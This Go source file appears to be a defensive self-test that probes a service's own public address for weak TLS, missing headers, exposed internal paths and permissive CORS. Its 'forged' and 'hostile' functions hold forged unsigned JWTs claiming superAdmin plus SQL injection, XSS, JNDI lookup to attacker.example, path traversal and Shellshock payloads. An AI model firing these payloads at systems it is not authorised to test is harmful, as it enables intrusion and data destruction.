package check

import (
	"context"
	"crypto/tls"
	"encoding/base64"
	"fmt"
	"net"
	"net/http"
	"net/url"
	"strconv"
	"strings"
	"time"
)

// Security probes the public address the way an outsider would: the TLS it
// offers, the headers it sends, what it hides, and how it answers forged
// sign-ins, hostile input and oversized requests. Every probe is a request
// that must be refused; none of them changes anything on the server.
func (l *Live) Security(ctx context.Context) *Report {
	r := NewReport("security")
	u, err := url.Parse(l.Public)
	if err != nil || u.Host == "" {
		r.Check(Security, "address", "The public address is a URL", false, l.Public, "https://host")
		return r
	}
	first := l.send(ctx, request{url: l.Public + "/healthz", device: l.device("security")})
	if first.challenged() {
		r.Skipped(Security, "reach", "The public address answers", "Cloudflare challenged the request as a robot's; allow this server's address in Cloudflare")
		return r
	}
	if !r.Check(Security, "reach", "The public address answers", first.status == http.StatusNoContent, first.said(), "204 from /healthz").ok() {
		return r
	}
	l.transport(ctx, r, u)
	l.headers(r, first)
	l.hidden(ctx, r)
	l.forged(ctx, r)
	l.hostile(ctx, r)
	l.limits(ctx, r)
	l.answered(r, Security)
	return r
}

// transport checks the encryption between a visitor and the edge.
func (l *Live) transport(ctx context.Context, r *Report, u *url.URL) {
	if u.Scheme != "https" {
		r.Check(Security, "tls.scheme", "The public address is HTTPS", false, u.Scheme, "https")
		return
	}
	host := u.Hostname()
	addr := net.JoinHostPort(host, "443")
	dialer := &tls.Dialer{NetDialer: &net.Dialer{Timeout: 10 * time.Second}, Config: &tls.Config{ServerName: host, MinVersion: tls.VersionTLS12}}
	conn, err := dialer.DialContext(ctx, "tcp", addr)
	if err != nil {
		r.Check(Security, "tls.certificate", "The certificate is valid for the address", false, brief(err.Error()), "a trusted certificate")
		return
	}
	state := conn.(*tls.Conn).ConnectionState()
	_ = conn.Close()
	r.Check(Security, "tls.certificate", "The certificate is valid for the address", true, "trusted, for "+host, "a trusted certificate")
	version := map[uint16]string{tls.VersionTLS12: "TLS 1.2", tls.VersionTLS13: "TLS 1.3"}[state.Version]
	r.Check(Security, "tls.version", "The newest TLS is offered", state.Version == tls.VersionTLS13, version, "TLS 1.3")
	days := time.Until(state.PeerCertificates[0].NotAfter).Hours() / 24
	r.GradeHigh(Security, "tls.expiry", "The certificate is not about to expire", float64(int(days)), 14, 3, "days left")

	// TLS 1.0 and 1.1 are broken; an edge that still speaks them is refused
	// by the payment card standard.
	old := &tls.Dialer{NetDialer: &net.Dialer{Timeout: 10 * time.Second},
		Config: &tls.Config{ServerName: host, MinVersion: tls.VersionTLS10, MaxVersion: tls.VersionTLS11}} // #nosec G402 -- the probe offers the old versions to see them refused
	if c, err := old.DialContext(ctx, "tcp", addr); err == nil {
		_ = c.Close()
		r.Warned(Security, "tls.old", "TLS 1.0 and 1.1 are refused", "accepted", "refused: set the minimum TLS version to 1.2 in Cloudflare")
	} else {
		r.Check(Security, "tls.old", "TLS 1.0 and 1.1 are refused", true, "refused", "refused")
	}

	plain := l.send(ctx, request{url: "http://" + host + "/healthz", device: l.device("security")})
	location := plain.header.Get("Location")
	redirected := plain.status >= 301 && plain.status <= 308 && strings.HasPrefix(location, "https://")
	r.Check(Security, "tls.redirect", "Plain HTTP is sent on to HTTPS", redirected, plain.said()+" "+location, "a redirect to https://")
}

// headers checks what every answer carries.
func (l *Live) headers(r *Report, a answer) {
	h := a.header
	maxAge := 0
	for _, part := range strings.Split(h.Get("Strict-Transport-Security"), ";") {
		if v, ok := strings.CutPrefix(strings.TrimSpace(part), "max-age="); ok {
			maxAge, _ = strconv.Atoi(v)
		}
	}
	r.Check(Security, "headers.hsts", "Browsers are told to use HTTPS only, for a year or more", maxAge >= 31536000,
		h.Get("Strict-Transport-Security"), "max-age of 31536000 or more")
	r.Check(Security, "headers.nosniff", "Browsers are told not to guess content types", strings.EqualFold(h.Get("X-Content-Type-Options"), "nosniff"),
		h.Get("X-Content-Type-Options"), "nosniff")
	r.Check(Security, "headers.frame", "The answers may not be shown inside another site", strings.EqualFold(h.Get("X-Frame-Options"), "DENY"),
		h.Get("X-Frame-Options"), "DENY")
	r.Check(Security, "headers.referrer", "The address of a page is not passed on to other sites", h.Get("Referrer-Policy") != "",
		h.Get("Referrer-Policy"), "a referrer policy")
	r.Check(Security, "headers.request-id", "Every answer carries an ID to find it in the logs", h.Get("X-Request-Id") != "", h.Get("X-Request-Id"), "an ID")
	server, powered := h.Get("Server"), h.Get("X-Powered-By")
	leaks := powered != "" || strings.ContainsAny(server, "0123456789")
	r.Check(Security, "headers.software", "The software and its version are not announced", !leaks,
		strings.TrimSpace("Server: "+server+" "+powered), "no product version")
	insecure := 0
	for _, cookie := range h.Values("Set-Cookie") {
		if !strings.Contains(strings.ToLower(cookie), "secure") {
			insecure++
		}
	}
	r.Check(Security, "headers.cookies", "No cookie is set without the Secure flag", insecure == 0, strconv.Itoa(insecure), "none")
}

// hidden asks for what must not be reachable from outside.
func (l *Live) hidden(ctx context.Context, r *Report) {
	paths := []string{"/readyz", "/metrics", "/debug/pprof/", "/debug/vars", "/.env", "/.git/config", "/admin", "/server-status",
		"/v1/../readyz", "/v1/%2e%2e/%2e%2e/etc/passwd", "/actuator/health", "/swagger.json", "/backup.sql"}
	hidden, total := 0, 0
	var open []string
	for _, p := range paths {
		a := l.send(ctx, request{url: l.Public + p, device: l.device("security")})
		// A request the rate limit stopped says nothing about the path.
		if a.status == http.StatusTooManyRequests {
			continue
		}
		total++
		if a.err == nil && a.status >= 400 && a.status < 500 {
			hidden++
		} else {
			open = append(open, p+" answered "+a.said())
		}
	}
	measured := fmt.Sprintf("%d of %d", hidden, total)
	if len(open) > 0 {
		measured += ": " + strings.Join(open, "; ")
	}
	r.Share(Security, "hidden", "Internal pages, profiles, settings files and backups are not reachable", hidden, total, measured, "every path refused")

	cors := l.send(ctx, request{url: l.Public + "/v1/config", device: l.device("security"), headers: map[string]string{"Origin": "https://attacker.example"}})
	allowed := cors.header.Get("Access-Control-Allow-Origin")
	r.Check(Security, "cors", "A foreign website may not read the API from a visitor's browser", allowed == "" || allowed == "null",
		"Access-Control-Allow-Origin: "+allowed, "no permission for an unknown site")
}

// forged presents sign-ins nobody issued.
func (l *Live) forged(ctx context.Context, r *Report) {
	b64 := func(s string) string { return base64.RawURLEncoding.EncodeToString([]byte(s)) }
	claims := b64(`{"sub":"` + placeholder + `","aud":"app","role":"superAdmin","exp":4102444800}`)
	tokens := []struct{ name, value string }{
		{"random letters", "Bearer not-a-token"},
		{"an empty token", "Bearer "},
		{"a token that asks for no signature", "Bearer " + b64(`{"alg":"none","typ":"JWT"}`) + "." + claims + "."},
		{"a token signed with a shared secret", "Bearer " + b64(`{"alg":"HS256","typ":"JWT"}`) + "." + claims + "." + b64("signature")},
		{"a token with a forged signature", "Bearer " + b64(`{"alg":"EdDSA","typ":"JWT"}`) + "." + claims + "." + b64(strings.Repeat("s", 64))},
		{"a password in place of a token", "Basic " + base64.StdEncoding.EncodeToString([]byte("admin:admin"))},
		{"SQL in place of a token", "Bearer ' OR '1'='1"},
		{"a token of 8,000 letters", "Bearer " + strings.Repeat("A", 8000)},
	}
	targets := []string{"/v1/me", "/admin/v1/me", "/admin/v1/dashboard"}
	refused, total := 0, 0
	var wrong []string
	for _, t := range tokens {
		for _, path := range targets {
			a := l.send(ctx, request{url: l.Public + path, device: l.device("security"), headers: map[string]string{"Authorization": t.value}})
			if a.status == http.StatusTooManyRequests {
				continue
			}
			total++
			if a.err == nil && a.status >= 400 && a.status < 500 {
				refused++
			} else {
				wrong = append(wrong, fmt.Sprintf("%s on %s answered %s", t.name, path, a.said()))
			}
		}
	}
	measured := fmt.Sprintf("%d of %d", refused, total)
	if len(wrong) > 0 {
		measured += ": " + strings.Join(wrong[:min(3, len(wrong))], "; ")
	}
	r.Share(Security, "forged", "Forged, unsigned and malformed sign-ins are refused, for the app and for staff", refused, total, measured, "every one refused")
}

// hostile sends input written to break a query, a page or a file path.
func (l *Live) hostile(ctx context.Context, r *Report) {
	payloads := []string{
		`' OR '1'='1`, `'; DROP TABLE identity.users; --`, `" UNION SELECT password_hash FROM identity.users --`,
		`1; SELECT pg_sleep(10)`, `<script>alert(1)</script>`, `"><img src=x onerror=alert(1)>`, `{{7*7}}`, `${jndi:ldap://attacker.example/a}`,
		`../../../../etc/passwd`, `..%2f..%2f..%2fetc%2fpasswd`, `%0d%0aSet-Cookie:%20a=b`, "\x00\x01\x02", `(){ :; }; echo hit`,
	}
	places := []string{"/v1/locations/suggest?q=", "/v1/search/parse?q=", "/v1/listings/search?placeId=", "/v1/search/helpers?city=", "/v1/plans?audience="}
	safe, total, limited := 0, 0, 0
	var wrong []string
	for _, payload := range payloads {
		for _, place := range places {
			a := l.send(ctx, request{url: l.Public + place + url.QueryEscape(payload), device: l.device("security")})
			if a.status == http.StatusTooManyRequests {
				limited++
				continue
			}
			total++
			// Safe: answered, no server error, well inside the time a
			// delayed query would take, and never as a web page.
			html := strings.Contains(a.header.Get("Content-Type"), "text/html") && a.status < 400
			if a.err == nil && a.status < 500 && a.took < 5*time.Second && !html {
				safe++
			} else {
				wrong = append(wrong, fmt.Sprintf("%s%s answered %s in %s", place, brief(payload), a.said(), a.took.Round(time.Millisecond)))
			}
		}
	}
	measured := fmt.Sprintf("%d of %d", safe, total)
	if len(wrong) > 0 {
		measured += ": " + strings.Join(wrong[:min(3, len(wrong))], "; ")
	}
	r.Share(Security, "hostile", "Input written to break a query, a page or a file path does no harm", safe, total, measured, "every one answered safely")
	if limited > 0 {
		r.Note("%d hostile request(s) answered 429 and were left out: the rate limit stopped them first", limited)
	}
}

// limits sends more than the server should take.
func (l *Live) limits(ctx context.Context, r *Report) {
	// Nginx takes bodies up to 4 MB; this one is 5 MB.
	big := make([]byte, 5<<20)
	for i := range big {
		big[i] = 'a'
	}
	a := l.send(ctx, request{method: http.MethodPost, url: l.Public + "/v1/auth/email/otp", body: big, device: l.device("security")})
	r.Check(Security, "limits.body", "A body of 5 MB is refused", a.err == nil && a.status >= 400 && a.status < 500, a.said(), "refused (413)")

	huge := l.send(ctx, request{url: l.Public + "/v1/config", device: l.device("security"), headers: map[string]string{"X-Padding": strings.Repeat("a", 64<<10)}})
	r.Check(Security, "limits.header", "A header of 64 KB is refused", huge.err != nil || (huge.status >= 400 && huge.status < 500), huge.said(), "refused")

	trace := l.send(ctx, request{method: http.MethodTrace, url: l.Public + "/v1/config", device: l.device("security")})
	r.Check(Security, "limits.trace", "The TRACE method is refused", trace.err != nil || (trace.status >= 400 && trace.status < 500), trace.said(), "refused")
}
